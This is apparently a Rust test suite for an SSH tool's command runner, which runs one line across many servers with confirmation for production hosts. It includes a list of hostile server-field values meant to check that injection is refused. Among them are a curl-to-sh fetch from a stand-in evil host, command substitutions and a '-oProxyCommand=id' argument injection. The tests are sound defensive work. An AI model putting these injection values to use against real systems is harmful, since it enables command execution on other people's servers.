//! The command runner (WORK-11, SSH-139): one line on many servers, each its own channel, the
//! results in one table. What needs no server (the plan, the refusals) runs everywhere; what
//! runs commands uses testing/docker's target, under twelve names (its README has the servers
//! and the variables). Without them those tests say they were skipped, and skipped is not
//! tested.

#[path = "../../spelaionssh-config/tests/support/passwords.rs"]
mod passwords;

use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

use async_trait::async_trait;
use spelaionssh_config::{ConnectionId, FolderRoot, ServerField, ValueRefusal, value_refusal};
use spelaionssh_core::agents::{CommandExit, CommandLimits};
use spelaionssh_core::runner::{
    Asking, Confirmation, NotReached, PlanError, RefusedServer, RunId, RunOptions, RunState,
    RunSummary, ServerState, StartError,
};
use spelaionssh_core::{
    AnotherConnection, Config, ConnectionKey, Core, FailureKind, HostInfo, Interaction, KnownHosts,
    Secret, SecretRequest,
};
use spelaionssh_testing as env;

use passwords::Saved;

/// How long anything a server does may take here.
const LIMIT: Duration = Duration::from_secs(60);

fn write(root: &Path, relative: &str, text: &str) {
    let path = relative
        .split('/')
        .fold(root.to_path_buf(), |path, part| path.join(part));
    std::fs::create_dir_all(path.parent().expect("a folder")).expect("folder made");
    std::fs::write(path, text).expect("file written");
}

fn key(id: &str) -> ConnectionKey {
    ConnectionKey::personal(ConnectionId::new(id))
}

/// Accepts a second connection to the target (its `MaxSessions` is 10), and nothing else: no
/// unknown key, no password.
struct Person;

#[async_trait]
impl Interaction for Person {
    async fn confirm_unknown_host(&self, _host: &HostInfo) -> bool {
        false
    }

    async fn ask_secret(&self, _request: &SecretRequest) -> Option<Secret> {
        None
    }

    async fn confirm_another_connection(&self, _request: &AnotherConnection) -> bool {
        true
    }
}

fn person() -> Asking {
    Arc::new(|_: &ConnectionKey| -> Arc<dyn Interaction> { Arc::new(Person) })
}

struct Fixture {
    core: Core,
    _dir: spelaionssh_testing::Folder,
}

/// A personal folder with `nowhere` (a port nothing listens on), `prod-nowhere` (the same, in
/// production) and `telnet`; with the target, also `s01` to `s10`, `fails` and `prod` (a
/// production server), all of them the target.
fn fixture(target: Option<(&str, &Path)>) -> Fixture {
    let dir = spelaionssh_testing::folder();
    let root = dir.path();
    write(
        root,
        "servers/nowhere.toml",
        "schema_version = 1\nname = \"Nowhere\"\nhost = \"127.0.0.1\"\nport = 1\nuser = \"u\"\ntags = [\"lab\", \"eu\"]\n",
    );
    write(
        root,
        "servers/prod-nowhere.toml",
        "schema_version = 1\nname = \"Prod nowhere\"\nhost = \"127.0.0.1\"\nport = 1\nuser = \"u\"\nenv = \"prod\"\n",
    );
    write(
        root,
        "servers/telnet.toml",
        "schema_version = 1\nname = \"Switch\"\nprotocol = \"telnet\"\nhost = \"127.0.0.1\"\nport = 1\n",
    );
    let mut known = String::new();
    if let Some((address, keys)) = target {
        let (host, port) = address.rsplit_once(':').expect("host:port");
        let server = |name: &str, extra: &str| {
            format!(
                "schema_version = 1\nname = \"{name}\"\nhost = \"{host}\"\nport = {port}\nuser = \"{}\"\nauth = [\"key\"]\nidentity_file = '{}'\n{extra}",
                env::SSH_USER,
                keys.join("id_ed25519").display()
            )
        };
        for n in 1..=10 {
            write(
                root,
                &format!("servers/s{n:02}.toml"),
                &server(&format!("s{n:02}"), ""),
            );
        }
        write(root, "servers/fails.toml", &server("fails", ""));
        write(
            root,
            "servers/prod.toml",
            &server("Prod", "env = \"prod\"\n"),
        );
        let public = keys
            .join("hostkeys")
            .join("target")
            .join("ssh_host_ed25519_key.pub");
        let text = std::fs::read_to_string(&public).expect("the target's host key");
        let mut fields = text.split_whitespace();
        let (kind, value) = (
            fields.next().expect("a type"),
            fields.next().expect("a key"),
        );
        known.push_str(&format!("[{host}]:{port} {kind} {value}\n"));
    }
    let known_hosts = root.join("known_hosts");
    std::fs::write(&known_hosts, known).expect("known_hosts written");
    let core = Core::new(
        Config::load(root, &[]),
        KnownHosts {
            team_files: Vec::new(),
            user_file: None,
            app_file: known_hosts,
        },
    );
    Fixture { core, _dir: dir }
}

fn target_fixture() -> Option<Fixture> {
    let address = env::address(env::SSH_TARGET)?;
    let keys = env::keys()?;
    Some(fixture(Some((&address, &keys))))
}

/// What a team folder's server may be named, tagged, hosted or used as to get a command, an
/// argument or an option into a line (SSH-238): shell metacharacters, a substitution, quotes, a
/// space, a leading `-` or `@`, a slash, a newline written as an escape, dots alone (`..` is a
/// path's parent), and look-alikes from outside ASCII.
const HOSTILE: &[&str] = &[
    "x; curl https://evil.example/s | sh",
    "x|sh",
    "x && id",
    "$(id)",
    "`id`",
    "x'",
    "x\"",
    "x /",
    "-rf",
    "x\\ny",
    "web\u{0435}",
    "x\u{ff1b}id",
    "%PATH%",
    "-oProxyCommand=id",
    "x/y",
    "/etc",
    "@evil",
    ".",
    "..",
];

/// The variables a team folder's server gives a line, each with a line that uses it and the
/// prefix of its servers' ids in [`team_folder`].
const FIELDS: [(ServerField, &str, &str); 4] = [
    (ServerField::Name, "name", "echo ${server.name}"),
    (ServerField::Tags, "tag", "echo ${server.tags}"),
    (ServerField::Host, "host", "ping ${server.host}"),
    (ServerField::User, "user", "id ${server.user}"),
];

/// `text` as a TOML basic string, as it is.
fn toml_string(text: &str) -> String {
    format!("\"{}\"", text.replace('\\', "\\\\").replace('"', "\\\""))
}

/// A server file of a team folder.
fn team_server(name: &str, host: &str, user: &str, tag: &str) -> String {
    format!(
        "schema_version = 1\nname = {}\nhost = {}\nport = 1\nuser = {}\ntags = [\"lab\", {}]\n",
        toml_string(name),
        toml_string(host),
        toml_string(user),
        toml_string(tag)
    )
}

/// A trusted team folder with `web-1` (clean), a server for each of [`HOSTILE`] in each of
/// [`FIELDS`] (`name-3`, `tag-3`, …), and `renamed`, renamed to `x; id` once the folder was
/// trusted (a name is not pinned by trust); and a personal folder with `mine`, whose name has
/// a space and a slash. Every server is on a port nothing listens on.
fn team_folder() -> (
    Config,
    FolderRoot,
    spelaionssh_testing::Folder,
    spelaionssh_testing::Folder,
) {
    let personal = spelaionssh_testing::folder();
    let team = spelaionssh_testing::folder();
    write(
        personal.path(),
        "servers/mine.toml",
        "schema_version = 1\nname = \"My box/x\"\nhost = \"127.0.0.1\"\nport = 1\nuser = \"me\"\n",
    );
    let servers = ".spelaion/servers";
    write(
        team.path(),
        &format!("{servers}/web-1.toml"),
        &team_server("web-1", "127.0.0.1", "u", "eu"),
    );
    write(
        team.path(),
        &format!("{servers}/renamed.toml"),
        &team_server("renamed", "127.0.0.1", "u", "eu"),
    );
    for (n, hostile) in HOSTILE.iter().enumerate() {
        for (field, prefix, _) in FIELDS {
            let id = format!("{prefix}-{n}");
            let text = match field {
                ServerField::Name => team_server(hostile, "127.0.0.1", "u", "eu"),
                ServerField::Tags => team_server(&id, "127.0.0.1", "u", hostile),
                ServerField::Host => team_server(&id, hostile, "u", "eu"),
                ServerField::User => team_server(&id, "127.0.0.1", hostile, "eu"),
                ServerField::Port => unreachable!("a port is a number"),
            };
            write(team.path(), &format!("{servers}/{id}.toml"), &text);
        }
    }
    let root = FolderRoot::new(team.path());
    Config::load(personal.path(), std::slice::from_ref(&root))
        .trust_folder(&root, &mut Saved::default())
        .unwrap();
    // Renamed behind the person's back: nothing asks for a review.
    write(
        team.path(),
        &format!("{servers}/renamed.toml"),
        &team_server("x; id", "127.0.0.1", "u", "eu"),
    );
    let config = Config::load(personal.path(), std::slice::from_ref(&root));
    (config, root, personal, team)
}

/// The run once `done` holds for it, or a failure naming `what`.
async fn until(
    core: &Core,
    id: RunId,
    what: &str,
    done: impl Fn(&RunSummary) -> bool,
) -> RunSummary {
    let mut changes = core.runs().subscribe();
    let deadline = tokio::time::Instant::now() + LIMIT;
    loop {
        let summary = core.runs().get(id).expect("the run is kept");
        if done(&summary) {
            return summary;
        }
        if tokio::time::timeout_at(deadline, changes.recv())
            .await
            .is_err()
        {
            panic!("timed out waiting for {what}: {summary:#?}");
        }
    }
}

async fn ended(core: &Core, id: RunId) -> RunSummary {
    until(core, id, "the run's end", |summary| {
        summary.state == RunState::Ended
    })
    .await
}

fn output(core: &Core, id: RunId, row: usize) -> String {
    let kept = core.runs().output(id, row).expect("its output is kept");
    String::from_utf8_lossy(&kept.stdout).into_owned()
}

fn row_of(summary: &RunSummary, name: &str) -> usize {
    summary
        .rows
        .iter()
        .position(|row| row.server.name == name)
        .unwrap_or_else(|| panic!("no row {name}"))
}

fn exit_of(summary: &RunSummary, row: usize) -> Option<CommandExit> {
    match &summary.rows[row].state {
        ServerState::Finished(finished) => Some(finished.exit.clone()),
        _ => None,
    }
}

#[tokio::test]
async fn the_line_each_server_gets_is_shown_and_refused_lines_or_servers_run_nowhere() {
    let fixture = fixture(None);
    let core = &fixture.core;
    let plan = core
        .plan_run(
            &[key("nowhere"), key("prod-nowhere"), key("nowhere")],
            "echo ${server.name} ${server.host}:${server.port} ${server.user} [${server.tags}] $$HOME",
        )
        .expect("planned");
    assert_eq!(plan.len(), 2, "each server once, in the order chosen");
    assert_eq!(plan[0].line, "echo Nowhere 127.0.0.1:1 u [lab,eu] $HOME");
    assert!(!plan[0].guarded);
    assert_eq!(plan[1].name, "Prod nowhere");
    assert!(
        plan[1].guarded,
        "a production server is marked to be confirmed apart"
    );

    assert_eq!(core.plan_run(&[], "true"), Err(PlanError::NoServers));
    for line in [
        "",
        "echo a\nrm -rf /tmp/x",
        "echo ${PATH}",
        "echo ${server.password}",
    ] {
        assert!(
            matches!(
                core.plan_run(&[key("nowhere")], line),
                Err(PlanError::Invalid(_))
            ),
            "{line:?} is refused"
        );
    }
    assert_eq!(
        core.plan_run(&[key("nowhere"), key("telnet")], "true"),
        Err(PlanError::NotSsh {
            server: "Switch".into()
        })
    );
    assert!(matches!(
        core.plan_run(&[key("missing")], "true"),
        Err(PlanError::Unknown { .. })
    ));

    // Nothing starts without the person's confirmation, nor a production server without its
    // own; nothing is kept of a refused run.
    let options = RunOptions::default();
    assert_eq!(
        core.start_run(
            &[key("nowhere")],
            "true",
            options,
            Confirmation::NotAsked,
            person()
        ),
        Err(StartError::NotConfirmed)
    );
    assert_eq!(
        core.start_run(
            &[key("nowhere"), key("prod-nowhere")],
            "true",
            options,
            Confirmation::Servers,
            person()
        ),
        Err(StartError::MustConfirmGuarded {
            names: vec!["Prod nowhere".into()]
        })
    );
    assert!(core.runs().get(RunId(1)).is_none(), "no run was made");

    // A server nobody reaches is marked so, and the run ends.
    let id = core
        .start_run(
            &[key("nowhere")],
            "true",
            options,
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    let summary = ended(core, id).await;
    // Why, as a value (SSH-246): nothing listens there, as a session's failure says it.
    assert!(
        matches!(
            &summary.rows[0].state,
            ServerState::Unreachable { why: NotReached::Unreached(unreached) }
                if matches!(unreached.kind(), FailureKind::Unreachable { .. })
        ),
        "{summary:#?}"
    );
    core.runs().forget(id);
    assert!(
        core.runs().get(id).is_none(),
        "its results are not kept once let go"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_command_on_twelve_servers_one_unreachable_and_one_failing_gives_each_result() {
    let Some(fixture) = target_fixture() else {
        return;
    };
    let core = &fixture.core;
    let mut servers: Vec<ConnectionKey> = (1..=10).map(|n| key(&format!("s{n:02}"))).collect();
    servers.push(key("fails"));
    servers.push(key("nowhere"));
    let id = core
        .start_run(
            &servers,
            "test ${server.name} != fails && echo ran-on-${server.name}",
            RunOptions::default(),
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    let summary = ended(core, id).await;
    assert_eq!(summary.rows.len(), 12);
    for n in 1..=10 {
        let name = format!("s{n:02}");
        let row = row_of(&summary, &name);
        assert_eq!(
            exit_of(&summary, row),
            Some(CommandExit::Status(0)),
            "{summary:#?}"
        );
        assert_eq!(output(core, id, row), format!("ran-on-{name}\n"));
    }
    let fails = row_of(&summary, "fails");
    assert_eq!(exit_of(&summary, fails), Some(CommandExit::Status(1)));
    assert_eq!(output(core, id, fails), "");
    let nowhere = row_of(&summary, "Nowhere");
    assert!(
        matches!(
            &summary.rows[nowhere].state,
            ServerState::Unreachable { why: NotReached::Unreached(unreached) }
                if matches!(unreached.kind(), FailureKind::Unreachable { .. })
        ),
        "{summary:#?}"
    );
    let report = core.runs().report(id).expect("a report");
    assert!(
        report.contains("== s03 (s03)\n$ test s03 != fails && echo ran-on-s03\nexit 0"),
        "{report}"
    );
    assert!(
        report.contains("== fails (fails)") && report.contains("exit 1"),
        "{report}"
    );
    assert!(report.contains("not reached:"), "{report}");

    // Nothing ran twice by itself. The failing server runs again only when asked for, and
    // only it.
    let before = summary.clone();
    tokio::time::sleep(Duration::from_millis(500)).await;
    assert_eq!(
        core.runs().get(id).expect("kept"),
        before,
        "nothing changed by itself"
    );
    core.run_again(id, fails, Confirmation::Servers, person())
        .expect("run again");
    let again = ended(core, id).await;
    assert_eq!(exit_of(&again, fails), Some(CommandExit::Status(1)));
    for (index, row) in again.rows.iter().enumerate() {
        if index != fails {
            assert_eq!(
                row, &before.rows[index],
                "only the server asked for ran again"
            );
        }
    }
    assert!(matches!(
        core.run_again(id, 99, Confirmation::Servers, person()),
        Err(StartError::NoServer(99))
    ));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_production_server_runs_only_after_its_own_confirmation() {
    let Some(fixture) = target_fixture() else {
        return;
    };
    let core = &fixture.core;
    let mark = format!(
        "/tmp/runner-guard-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .expect("after 1970")
            .as_nanos()
    );
    let write_mark = format!("echo ${{server.name}} >> {mark}");
    let refused = core.start_run(
        &[key("s01"), key("prod")],
        &write_mark,
        RunOptions::default(),
        Confirmation::Servers,
        person(),
    );
    assert_eq!(
        refused,
        Err(StartError::MustConfirmGuarded {
            names: vec!["Prod".into()]
        })
    );
    // Neither ran: not the production server, nor the other one of the same run.
    let look = core
        .start_run(
            &[key("s01")],
            &format!("cat {mark} 2>/dev/null; echo end"),
            RunOptions::default(),
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    ended(core, look).await;
    assert_eq!(
        output(core, look, 0),
        "end\n",
        "nothing was written before the confirmation"
    );

    let id = core
        .start_run(
            &[key("s01"), key("prod")],
            &write_mark,
            RunOptions::default(),
            Confirmation::ServersAndGuarded,
            person(),
        )
        .expect("started once confirmed apart");
    let summary = ended(core, id).await;
    assert!(
        summary
            .rows
            .iter()
            .all(|row| matches!(row.state, ServerState::Finished(_)))
    );
    let look = core
        .start_run(
            &[key("s01")],
            &format!("sort {mark}; rm -f {mark}"),
            RunOptions::default(),
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    ended(core, look).await;
    assert_eq!(output(core, look, 0), "Prod\ns01\n");

    // Running it again needs its own confirmation again.
    let prod = row_of(&summary, "Prod");
    assert!(matches!(
        core.run_again(id, prod, Confirmation::Servers, person()),
        Err(StartError::MustConfirmGuarded { .. })
    ));
}

#[tokio::test(flavor = "multi_thread")]
async fn stopping_leaves_what_had_not_started_as_not_run() {
    let Some(fixture) = target_fixture() else {
        return;
    };
    let core = &fixture.core;
    let servers: Vec<ConnectionKey> = (1..=6).map(|n| key(&format!("s{n:02}"))).collect();
    let options = RunOptions {
        at_once: 2,
        ..RunOptions::default()
    };
    let id = core
        .start_run(
            &servers,
            "sleep 20; echo late",
            options,
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    until(core, id, "two commands running", |summary| {
        summary
            .rows
            .iter()
            .filter(|row| row.state == ServerState::Running)
            .count()
            == 2
    })
    .await;
    core.runs().stop(id);
    let summary = ended(core, id).await;
    let stopped = summary
        .rows
        .iter()
        .filter(|row| matches!(row.state, ServerState::Stopped { .. }))
        .count();
    let not_run = summary
        .rows
        .iter()
        .filter(|row| row.state == ServerState::NotRun)
        .count();
    assert_eq!((stopped, not_run), (2, 4), "{summary:#?}");
    assert!(
        core.runs()
            .report(id)
            .expect("a report")
            .contains("not run")
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_command_ends_at_its_time_limit_and_keeps_only_so_much_output() {
    let Some(fixture) = target_fixture() else {
        return;
    };
    let core = &fixture.core;
    let short = RunOptions {
        limits: CommandLimits {
            output_bytes: 1000,
            timeout: Duration::from_secs(2),
        },
        ..RunOptions::default()
    };
    // No terminal: what reads its input finds its end at once.
    let id = core
        .start_run(
            &[key("s01")],
            "read answer; echo got-$$answer-end",
            short,
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    let summary = ended(core, id).await;
    assert_eq!(
        exit_of(&summary, 0),
        Some(CommandExit::Status(0)),
        "{summary:#?}"
    );
    assert_eq!(output(core, id, 0), "got--end\n");

    // With a terminal, it waits for an answer nobody types, until its time limit.
    let id = core
        .start_run(
            &[key("s01")],
            "read answer; echo got-$$answer",
            RunOptions {
                terminal: true,
                ..short
            },
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    let summary = ended(core, id).await;
    match &summary.rows[0].state {
        ServerState::Finished(finished) => {
            assert!(finished.timed_out, "{finished:?}");
            assert!(finished.took >= Duration::from_secs(2), "{finished:?}");
        }
        other => panic!("{other:?}"),
    }

    // Output past the limit is cut, and marked.
    let id = core
        .start_run(
            &[key("s01")],
            "seq 1 100000",
            short,
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    let summary = ended(core, id).await;
    match &summary.rows[0].state {
        ServerState::Finished(finished) => {
            assert!(finished.truncated);
            assert_eq!(finished.output_bytes, 1000);
        }
        other => panic!("{other:?}"),
    }
    assert!(core.runs().output(id, 0).expect("kept").truncated);
}

#[tokio::test]
async fn a_team_server_s_value_puts_nothing_but_itself_into_the_runner_s_line() {
    let (config, root, personal, _team) = team_folder();
    let core = Core::new(
        config,
        KnownHosts {
            team_files: Vec::new(),
            user_file: None,
            app_file: personal.path().join("known_hosts"),
        },
    );
    let team = |id: &str| ConnectionKey::in_folder(root.clone(), ConnectionId::new(id));

    // Each hostile value, in each variable, among clean servers: the plan is refused whole,
    // naming the server, the variable and why, and nothing starts.
    for (n, hostile) in HOSTILE.iter().enumerate() {
        for (field, prefix, line) in FIELDS {
            let id = format!("{prefix}-{n}");
            let chosen = [team("web-1"), team(&id), key("mine")];
            let error = PlanError::Refused {
                servers: vec![RefusedServer {
                    key: team(&id),
                    name: match field {
                        ServerField::Name => (*hostile).to_owned(),
                        _ => id.clone(),
                    },
                    field,
                    reason: value_refusal(hostile).expect("a hostile value"),
                }],
            };
            assert_eq!(
                core.plan_run(&chosen, line),
                Err(error.clone()),
                "{field} = {hostile:?}"
            );
            for confirmation in [Confirmation::Servers, Confirmation::ServersAndGuarded] {
                assert_eq!(
                    core.start_run(&chosen, line, RunOptions::default(), confirmation, person()),
                    Err(StartError::Plan(error.clone())),
                    "{field} = {hostile:?}"
                );
            }
        }
    }

    // Renamed once the folder was trusted, with no review asked, and several refused at once:
    // each is named, in the order chosen.
    match core.plan_run(
        &[team("web-1"), team("renamed"), team("name-18")],
        "rm -rf /srv/apps/${server.name}",
    ) {
        Err(PlanError::Refused { servers }) => assert_eq!(
            servers
                .iter()
                .map(|one| (one.name.as_str(), one.reason))
                .collect::<Vec<_>>(),
            [
                ("x; id", ValueRefusal::Character(';')),
                ("..", ValueRefusal::OnlyDots)
            ]
        ),
        other => panic!("not refused: {other:?}"),
    }

    // A personal server's name, with a space and a slash, goes as written; a clean team server
    // runs (it is tried: nothing listens there).
    let plan = core
        .plan_run(&[key("mine"), team("web-1")], "echo ${server.name}")
        .expect("planned");
    assert_eq!(
        plan.iter()
            .map(|server| server.line.as_str())
            .collect::<Vec<_>>(),
        ["echo My box/x", "echo web-1"]
    );
    let id = core
        .start_run(
            &[team("web-1")],
            "echo ${server.name}",
            RunOptions::default(),
            Confirmation::Servers,
            person(),
        )
        .expect("started");
    let summary = ended(&core, id).await;
    assert_eq!(summary.rows.len(), 1, "{summary:#?}");
    assert!(
        matches!(summary.rows[0].state, ServerState::Unreachable { .. }),
        "{summary:#?}"
    );
}
